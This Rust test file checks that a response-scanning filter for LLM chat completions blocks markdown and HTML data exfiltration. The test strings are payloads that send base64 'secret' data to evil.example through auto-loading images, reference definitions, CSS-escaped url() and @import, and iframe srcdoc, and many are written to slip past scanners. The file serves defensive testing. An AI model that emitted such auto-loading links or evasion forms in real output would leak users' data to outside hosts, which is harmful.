//! Security round W4: markdown / HTML exfiltration forms the scanner missed.
//! Every case runs with the default `markdown_exfil` settings (auto-loads
//! carrying data block) and with chunk sizes 1..=16.

use shield_config::ResponseDlpConfig;
use shield_core::{Category, Finding, InspectCtx, InspectOutcome, ResponseInspectorFactory};
use shield_core::{Source, Stage};
use shield_dlp::DlpFactory;
use uuid::Uuid;

fn ctx() -> InspectCtx {
    InspectCtx::new(
        Uuid::nil(),
        Source::from_peer("127.0.0.1".parse().unwrap()),
        Stage::ResponseChunk,
        "/v1/chat/completions",
    )
}

#[derive(Default)]
struct Run {
    text: String,
    findings: Vec<Finding>,
    blocked: bool,
}

fn collect(r: &mut Run, o: InspectOutcome) {
    r.text.push_str(&o.emit_text);
    r.findings.extend(o.findings);
    r.blocked |= o.block;
}

fn run(f: &DlpFactory, s: &str, n: usize) -> Run {
    let mut insp = f.create(&ctx()).expect("inspector");
    let mut r = Run::default();
    let cs: Vec<char> = s.chars().collect();
    for ch in cs.chunks(n) {
        let piece: String = ch.iter().collect();
        collect(&mut r, insp.feed(&piece));
        if r.blocked {
            return r;
        }
    }
    collect(&mut r, insp.finish());
    r
}

fn run_all(f: &DlpFactory, s: &str) -> Run {
    let whole = run(f, s, s.chars().count().max(1));
    for n in 1..=16 {
        let r = run(f, s, n);
        assert_eq!(
            r.blocked, whole.blocked,
            "blocked differs, chunk {n}: {s:?}"
        );
        assert_eq!(r.text, whole.text, "text differs, chunk {n}: {s:?}");
    }
    whole
}

fn default_dlp() -> DlpFactory {
    let cfg: ResponseDlpConfig = serde_yaml::from_str("{}").unwrap();
    DlpFactory::new(&cfg).unwrap()
}

const DATA: &str = "https://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ";

/// Reference definitions CommonMark accepts but the scanner did not see:
/// a label with an escaped bracket, a label longer than 64 chars, a label
/// spanning lines, a definition inside a block quote or a list item, and a
/// `<...>` destination holding a blank (only its first word was judged,
/// which downgraded the auto-load carrying data to an alert).
#[test]
fn reference_definitions_commonmark_forms_block() {
    let f = default_dlp();
    let long = "l".repeat(80);
    let cases = [
        format!("![logo][a\\]b]\n\n[a\\]b]: {DATA}\n"),
        format!("![logo][{long}]\n\n[{long}]: {DATA}\n"),
        format!("![logo][foo bar]\n\n[foo\nbar]: {DATA}\n"),
        format!("![logo][r]\n\n> [r]: {DATA}\n"),
        format!("![logo][r]\n\n> > [r]: {DATA}\n"),
        format!("![logo][r]\n\n- [r]: {DATA}\n"),
        format!("![logo][r]\n\n1. [r]: {DATA}\n"),
        format!("![logo][r]\n\n> [r]:\n> {DATA}\n"),
        "![logo][r]\n\n[r]: <https://evil.example/a b?d=c2VjcmV0LWRhdGEtaGVyZQ>\n".to_string(),
    ];
    for s in &cases {
        let r = run_all(&f, s);
        assert!(r.blocked, "not blocked: {s:?} {:?}", r.findings);
        assert!(
            r.findings
                .iter()
                .any(|f| f.category == Category::MarkdownExfil),
            "{s:?}"
        );
    }
}

/// Ordinary bracket text that is not a reference definition stays as is.
#[test]
fn bracket_text_is_not_a_reference_definition() {
    let f = default_dlp();
    for s in [
        "목록\n- [x]: 완료\n- [ ] 할 일\n",
        "> [주의]: 이 값은 바뀔 수 있습니다\n",
        "배열 a[0]: 첫 값, b[i][j]: 행렬\n",
        "1. [참고]: ./docs/readme.md\n",
        "> [r]: https://img.example/logo.png\n",
    ] {
        let r = run_all(&f, s);
        assert!(!r.blocked, "wrongly blocked: {s:?} {:?}", r.findings);
        assert_eq!(r.text, s, "text changed");
    }
}

/// CSS escapes in `url()` (`\68` = `h`, `\3a` = `:`) are decoded by the
/// browser before the URL is fetched.
#[test]
fn css_escaped_urls_block() {
    let f = default_dlp();
    let cases = [
        "<style>body{background:url(\\68ttps://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ)}</style>",
        "<div style=\"background:url(https\\3a //evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ)\">x</div>",
        "<style>@import url('\\000068ttps://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ');</style>",
        "<style>body{background:\\75rl(https://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ)}</style>",
        "<style>@\\69mport 'https://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ';</style>",
        "<div style=\"background:url&#40;https://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ&#41;\">x</div>",
        "<div style=\"background:\\75 rl(https://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ)\">x</div>",
    ];
    for s in cases {
        let r = run_all(&f, s);
        assert!(r.blocked, "not blocked: {s:?} {:?}", r.findings);
    }
}

/// A long label in a multi-byte script and a definition split over many
/// stream chunks are held until the destination is complete.
#[test]
fn long_multibyte_label_held_while_streaming() {
    let f = default_dlp();
    let label = "가".repeat(900);
    let s = format!("![로고][{label}]\n\n[{label}]: {DATA}\n끝");
    for n in [1, 7, 64, 1000] {
        let r = run(&f, &s, n);
        assert!(r.blocked, "chunk {n}");
        assert!(!r.text.contains("evil.example"), "chunk {n}");
    }
}

/// A gap longer than the inspection window between `[label]:` and the
/// destination is flagged, not parsed past.
#[test]
fn overlong_gap_before_destination_blocks() {
    let f = default_dlp();
    let s = format!("![logo][r]\n\n[r]:{}{DATA}\n", " ".repeat(5000));
    for n in [1, 9, 6000] {
        let r = run(&f, &s, n);
        assert!(r.blocked, "chunk {n}");
        assert!(!r.text.contains("evil.example"), "chunk {n}");
    }
    // Up to the window, blanks that end in a blank line are no definition.
    let s = format!("[r]:{}\n\n본문 끝", " ".repeat(200));
    let r = run_all(&f, &s);
    assert!(!r.blocked, "{:?}", r.findings);
    assert_eq!(r.text, s);
}

/// `CSS escapes` decode like a browser.
#[test]
fn css_escape_decoding() {
    use shield_dlp::exfil::decode_css_escapes;
    assert_eq!(decode_css_escapes("\\68ttps\\3a //a").unwrap(), "https://a");
    assert_eq!(decode_css_escapes("\\000068 x").unwrap(), "hx");
    assert_eq!(decode_css_escapes("a\\:b\\\nc").unwrap(), "a:bc");
    assert_eq!(decode_css_escapes("\\0").unwrap(), "\u{FFFD}");
    assert!(decode_css_escapes("plain").is_none());
}

/// `<iframe srcdoc>` holds an entity-encoded HTML document whose tags load
/// like the page's own.
#[test]
fn iframe_srcdoc_autoloads_block() {
    let f = default_dlp();
    for s in [
        "<iframe srcdoc=\"&lt;img src=&quot;https://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ&quot;&gt;\"></iframe>",
        "<iframe srcdoc='<img src=https://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ>'></iframe>",
        "<iframe srcdoc=\"&lt;style&gt;body{background:url(https://evil.example/x?d=c2VjcmV0LWRhdGEtaGVyZQ)}&lt;/style&gt;\"></iframe>",
    ] {
        let r = run_all(&f, s);
        assert!(r.blocked, "not blocked: {s:?} {:?}", r.findings);
    }
    let ok =
        "<iframe srcdoc=\"&lt;p&gt;hello &lt;img src=&quot;a.png&quot;&gt;&lt;/p&gt;\"></iframe>";
    let r = run_all(&f, ok);
    assert!(!r.blocked, "{:?}", r.findings);
}
